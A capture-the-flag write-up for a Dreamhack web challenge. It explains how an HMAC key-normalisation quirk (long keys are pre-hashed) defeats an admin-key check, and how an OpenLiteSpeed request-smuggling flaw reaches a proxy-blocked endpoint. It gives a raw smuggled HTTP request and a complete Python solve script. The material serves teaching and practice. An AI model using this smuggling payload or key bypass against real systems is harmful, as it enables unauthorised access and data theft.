## Amo's Secret Message  

<img src="images/chall.png" width=600>

We are given a simple Flask server that allows users to store secret messages.  

The challenge description has a hint which mentions that the `secret_key` file in the dist matches that on the remote instance.  

<img src="images/hint.png" width=600>

The flag is stored as a message in the admin account, which has `secret` set to `1`.  

```python
def init_db(app):
    with app.app_context():
        db = get_db()
        with app.open_resource('schema.sql', mode='r') as f:
            db.cursor().executescript(f.read())
        db.commit()

    with open('secret_key', 'r') as f:
        secret_key = f.read().strip()

    with open('/flag', 'r') as f:
        flag = f.read().strip()

    username = "admin"
    hmac = generate_hmac(secret_key, username)
    print(f'init hmac: {hmac}',flush=True)
    secret = 1

    try:
        build_sql(
            'INSERT INTO messages VALUES (:secret_key, :username, :message, :hmac, :secret)',
            {"secret_key": secret_key, "username": username, "message": flag, "hmac": hmac, "secret": secret}
        )
    except Exception as e:
        print(e, flush=True)
```

Accounts have a unique HMAC that is generated from a Base64 secret key.  

```python
def generate_hmac(secret_key: str, message: str) -> str:
    return hmac.new(b64decode(secret_key), message.encode("utf-8"), sha256).hexdigest()
```

In `/api/v2/user/get`, only messages on accounts with `secret` set to `0` can be displayed.  

```python
@app.route("/api/v2/user/get", methods=["GET"])
def read_message():
	hmac = request.args.get("hmac").strip()
	try:
		data = get_message("SELECT * FROM messages WHERE hmac = :hmac", {"hmac": hmac}, one=True)
		if data["secret"]:
			return {"status": "fail", "code": 403, "message": f"This is secret message."}
		else:
			return {"status": "success", "code": 200, "message": f"{data['message']}"}
	except Exception as e:
		print(e, flush=True)
		return {"status": "fail", "code": 500, "message": f"There is no message."}
```

The server provides a `/api/v1/user/update` endpoint that allows us to update the `secret` of an account. The endpoint takes a user-supplied `secret_key`, generates a HMAC with that key and updates the account with that HMAC.  

However, even though the admin's `secret_key` provided in the dist matches the one on the remote instance as aforementioned, the endpoint implements a check that prevent us from using that exact key.  

```python
@app.route("/api/v1/user/update", methods=["GET"])
def update_value():
	secret_key = request.args.get("secret_key").strip()
	username = request.args.get("username").strip()
	key = request.args.get("key").strip()
	value = request.args.get("value").strip()

	with open("secret_key", "r") as f:
		SECRET_KEY = f.read().strip()

	if secret_key == SECRET_KEY or len(secret_key) > 88:
		return {"status": "fail", "code": 403, "message": "Admin secret key is avaliable in localhost."}
	
	if key != "message" and key != "secret":
		return {"status": "fail", "code": 400, "message": "Invalid key name."}

	hmac = generate_hmac(secret_key, username)
	try:
		build_sql(f"UPDATE messages SET {key} = :value WHERE hmac = :hmac", {"value": value, "hmac": hmac})
		return {"status": "success", "code": 200, "message": "Message updated Successfully."}

	except Exception as e:
		print(e, flush=True)
		return {"status": "fail", "code": 500, "message": f"{e}"}
```

Luckily, HMAC has a normalisation property that can be exploited to bypass this check.  

In HMAC, keys longer than `64` bytes are first hashed using SHA256, then the resulting key is padded to `64` bytes. We will notice that the original admin key is `66` bytes long, meaning HMAC normalises it beforehand.  

```python
len(base64.b64decode('RGF1bnRsZXNzIE9ic2VydmFudCBUcmFucXVpbCBIYWxsb3dlZCBBcmNhZGlhbiBDZWxlc3RpYWwgS25vd2xlZGdl'))   # 66
```

That means that if we SHA256 the original key before Base64-encoding the key again, we will get a different secret key that produces an identical HMAC, allowing us to bypass the check.  

```python
original = b64decode("RGF1bnRsZXNzIE9ic2VydmFudCBUcmFucXVpbCBIYWxsb3dlZCBBcmNhZGlhbiBDZWxlc3RpYWwgS25vd2xlZGdl")

normalised = sha256(original).digest()

# replacement key
secret_key = b64encode(normalised).decode()
```

However, there is still one more obstacle to overcome.  

The server uses OLS as a reverse proxy, and configures it to restrict access to `/api/v1` and its sub-endpoints, preventing us from accessing the update endpoint normally.     

```apacheconf
context /api/v1 {
    type static
    location /
    allowBrowse 0
    accessControl {
      deny ALL
    }
}
```

Luckily, [this article](https://github.com/litespeedtech/openlitespeed/issues/394) details that OLS has a request smuggling vuln.  

We can adapt from the article's demo payload to produce our own payload that smuggles a request to `/api/v1/user/update` with our replacement key.  

```http
GET /create HTTP/1.1\r\n
Host: localhost\r\n
X-Test: a\n
Content-Length: <length of smuggled request>\r\n
\r\n
GET /api/v1/user/update?username=admin&secret_key=<replacement secret key>&key=secret&value=0 HTTP/1.1\r\n
Host: localhost\r\n
\r\n
```

After sending that request, we just have to visit `/api/v2/user/get` with the admin HMAC to retrieve the flag.  

Below is my full solve script for this challenge.  

```python
import socket
import hmac
from hashlib import sha256
from base64 import b64encode, b64decode
import requests
from urllib.parse import quote

host = 'host3.dreamhack.games'
port = 22316

# produce identical effective hmac key
original = b64decode("RGF1bnRsZXNzIE9ic2VydmFudCBUcmFucXVpbCBIYWxsb3dlZCBBcmNhZGlhbiBDZWxlc3RpYWwgS25vd2xlZGdl")

normalised = sha256(original).digest()

secret_key = b64encode(normalised).decode()

admin_hmac = hmac.new(b64decode(secret_key), b'admin', sha256).hexdigest()

print('> Secret key:', secret_key)
print("> Admin HMAC:", admin_hmac)

# http request smuggling
payload = ''.join([
    f'GET /api/v1/user/update?username=admin&secret_key={quote(secret_key)}&key=secret&value=0 HTTP/1.1\r\n',
    f'Host: {host}\r\n',
    '\r\n'
])

body = ''.join([
    f"GET /create HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Test: a\n"
    f"Content-Length: {len(payload)}\r\n"
    f"\r\n",
    payload
]).encode()

s = socket.socket()
s.connect((host, port))
s.send(body)

resp = s.recv(4096)
s.close()

print("> Smuggled admin update")

# get flag
res = requests.get(f'http://{host}:{port}/api/v2/user/get', params={
    'hmac': admin_hmac
})

flag = res.json()['message']
print("Flag:", flag)
```

Flag: `DH{H0w_t0_ReAd_S3Cret_Me5sagE_?:YRrJtbEenwUnIRDnDnLtkg==}`